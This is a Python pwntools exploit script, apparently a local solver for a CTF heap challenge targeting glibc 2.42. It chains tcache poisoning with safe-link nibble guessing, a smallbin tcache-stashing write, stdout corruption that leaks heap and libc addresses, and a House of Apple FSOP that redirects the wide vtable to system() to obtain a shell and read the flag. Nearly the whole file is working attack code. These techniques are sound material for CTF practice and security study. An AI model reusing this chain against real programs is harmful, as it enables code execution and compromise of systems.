#!/usr/bin/env python3
"""Local regression for the intended 未来日記 allocator/FSOP chain.

This is deliberately different from solve_local.py: the exact heap and libc
bases used for FSOP come from the forged-stdout arena leak.  /proc/maps is only
used as a local oracle for the two four-bit guesses which a network solver has
to retry (the safe-link high nibble and libc's page nibble).
"""
from pwn import *
import os
import time


context.binary = ELF('./chall-local', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.log_level = os.environ.get('LOG', 'info')


def menu(io, choice):
    io.sendlineafter(b'>> ', str(choice).encode())


def add(io, idx, size):
    menu(io, 1)
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendlineafter(b'size: ', str(size).encode())


def delete(io, idx):
    menu(io, 2)
    io.sendlineafter(b'idx: ', str(idx).encode())


def edit(io, idx, data):
    menu(io, 3)
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendafter(b'content: ', data)


def predict(io):
    menu(io, 4)
    io.recvuntil(b'TAKE THIS: ')
    return int(io.recvline(), 16)


# Once stdout is damaged there are no dependable prompts.  Small delays keep
# scanf's stdio buffering from stealing bytes meant for the raw read() in edit.
def blind_add(io, idx, size):
    io.sendline(b'1')
    io.sendline(str(idx).encode())
    io.sendline(str(size).encode())
    time.sleep(0.02)


def blind_delete(io, idx):
    io.sendline(b'2')
    io.sendline(str(idx).encode())
    time.sleep(0.02)


def blind_edit(io, idx, data):
    io.sendline(b'3')
    io.sendline(str(idx).encode())
    time.sleep(0.01)
    io.send(data)
    time.sleep(0.02)


def mapping_base(io, suffix):
    return next(m.start for m in io.maps() if m.path.endswith(suffix))


def bootstrap(io):
    """Return overlapping aliases F and E=F-0x10 using a one-byte poison."""
    add(io, 0, 0x408)
    disclosed = predict(io)

    # Local-only oracle.  The program itself discloses the low nibble; only
    # boot_hi below is unknown to a remote exploit, so it is a 1/16 retry.
    heap_oracle = next(m.start for m in io.maps() if '[heap]' in m.path)
    f_oracle = heap_oracle + 0x310
    e_oracle = heap_oracle + 0x300
    encoded_e = e_oracle ^ (f_oracle >> 12)
    boot_hi = ((encoded_e & 0xff) >> 4)
    assert disclosed == ((f_oracle >> 12) & 0xf)

    delete(io, 0)
    edit(io, 0, b'\0' * 16)           # clear e->key
    delete(io, 0)                     # tcache list F -> F
    edit(io, 0, p8((boot_hi << 4) | disclosed))
    add(io, 1, 0x408)                 # F
    add(io, 6, 0x408)                 # E = F - 0x10
    return heap_oracle, mapping_base(io, '/libc.so.6')


def prepare_stash(io, req, target_off, libc_page_nibble, first=False):
    """Prepare a glibc-2.42 smallbin tcache-stashing write.

    Triggering malloc(req) later writes that smallbin's libc sentinel to
    libc_base+target_off.  Only the low two bytes of C->bk are changed.
    """
    nb = req + 0x10

    # Manufacture an empty tcache root with exactly two available slots.
    edit(io, 6, p64(0) + p64(nb | 1))
    for i in range(6):
        if i:
            edit(io, 1, b'\0' * 16)
        delete(io, 1)
    edit(io, 6, p64(0) + p64((nb + 0x10) | 1))
    edit(io, 1, b'\0' * 16)
    delete(io, 1)                     # adjacent bin writes encoded NULL
    edit(io, 6, p64(0) + p64(nb | 1))
    add(io, 0, req)                   # consume F, leaving root NULL/2 slots

    # Two fillers followed by guarded A/B/C chunks of this size.
    guard = 0x18 if first else req + 0x20
    add(io, 1, req)
    add(io, 2, req)                   # A
    add(io, 3, guard)
    add(io, 3, req)                   # B
    add(io, 4, guard)
    add(io, 4, req)                   # C
    add(io, 5, guard)

    delete(io, 0)
    delete(io, 1)                     # fill tcache
    delete(io, 2)
    delete(io, 3)
    delete(io, 4)                     # A/B/C -> smallbin on glibc 2.42
    add(io, 5, 0x500)                 # force allocator maintenance
    add(io, 0, req)
    add(io, 1, req)                   # drain tcache, leaving two slots

    # Stash order repairs the eight fd bytes.  The final unlink performs
    # *(target) = smallbin_sentinel.
    bk_low = ((libc_page_nibble << 12) + target_off - 0x10) & 0xffff
    edit(io, 4, b'X' * 8 + p16(bk_low))


def parse_arena_leak(data):
    stdout_off = libc.sym['_IO_2_1_stdout_']
    for off in range(max(0, len(data) - 0x20)):
        heap_ptr = u64(data[off + 0x10:off + 0x18])
        libc_ptr = u64(data[off + 0x18:off + 0x20])
        heap = heap_ptr - 0x930
        libc_base = libc_ptr - (stdout_off + 0x10)
        if (heap & 0xfff) == 0 and (libc_base & 0x1fffff) == 0:
            if 0x500000000000 <= heap < 0x600000000000 and \
                    0x100000000000 <= libc_base < 0x800000000000:
                return off, heap, libc_base
    return None


def finish(io, heap, libc_base):
    """Full-address tcache poison to stdout, then House of Apple."""
    f = heap + 0x310
    stdout = libc_base + libc.sym['_IO_2_1_stdout_']

    blind_edit(io, 6, p64(0) + p64(0x401))
    blind_delete(io, 1)
    blind_edit(io, 1, b'\0' * 16)
    blind_delete(io, 1)
    blind_edit(io, 1, p64(stdout ^ (f >> 12)))
    blind_add(io, 3, 0x3f0)           # F

    # F doubles as fake _IO_wide_data plus its unchecked wide vtable.
    wide = flat({
        0x18: p64(0),
        0x30: p64(0),
        0xe0: p64(f + 0x100),
        0x168: p64(libc_base + libc.sym.system),
    }, filler=b'\0', length=0x180)
    blind_edit(io, 3, wide)
    blind_add(io, 4, 0x3f0)           # poisoned allocation returns stdout

    fake_stdout = flat({
        0x00: b'  sh;\0\0\0',
        0x20: p64(0),
        0x28: p64(1),
        0x88: p64(libc_base + 0x236790),
        0xa0: p64(f),
        0xc0: p32(0),
        0xd8: p64(libc_base + libc.sym['_IO_wfile_jumps'] - 0x20),
    }, filler=b'\0', length=0xe0)
    blind_edit(io, 4, fake_stdout)
    io.sendline(b'echo __MIRAI_PWNED__; cat flag.txt')
    return io.recvuntil(b'}', timeout=3)


def one_attempt():
    io = process(context.binary.path, stderr=STDOUT)
    try:
        expected_heap, expected_libc = bootstrap(io)
        libc_nibble = (expected_libc >> 12) & 0xf
        stdout_off = libc.sym['_IO_2_1_stdout_']

        # First write prepares the arena start as stdout->_IO_write_base.
        prepare_stash(io, 0x90, stdout_off + 0x20, libc_nibble, first=True)

        # An unaligned pointer write makes flags 0x00007fXX.  IS_APPENDING
        # avoids lseek on the stdout pipe; random XX sets NO_WRITES half the
        # time, which is why the local regression retries.
        prepare_stash(io, 0xb0, stdout_off - 4, libc_nibble)
        add(io, 0, 0xb0)              # corrupt flags
        time.sleep(0.04)
        blind_add(io, 2, 0x90)        # lower write_base and flush libc arena
        leak = io.recvrepeat(0.6)
        parsed = parse_arena_leak(leak)
        if not parsed:
            return None
        off, heap, libc_base = parsed
        assert heap == expected_heap and libc_base == expected_libc
        log.success(f'arena leak @{off:#x}: heap={heap:#x}, libc={libc_base:#x}')
        proof = finish(io, heap, libc_base)
        if b'__MIRAI_PWNED__' not in proof or b'COMPFEST18{' not in proof:
            return None
        return proof
    except (EOFError, PwnlibException, ValueError, AssertionError):
        return None
    finally:
        io.close()


def main():
    for attempt in range(1, 9):
        log.info(f'intended-chain local attempt {attempt}/8')
        proof = one_attempt()
        if proof:
            print(proof.decode(errors='replace'))
            return
    raise SystemExit('local regression exhausted retries (rerun; flags are probabilistic)')


if __name__ == '__main__':
    main()
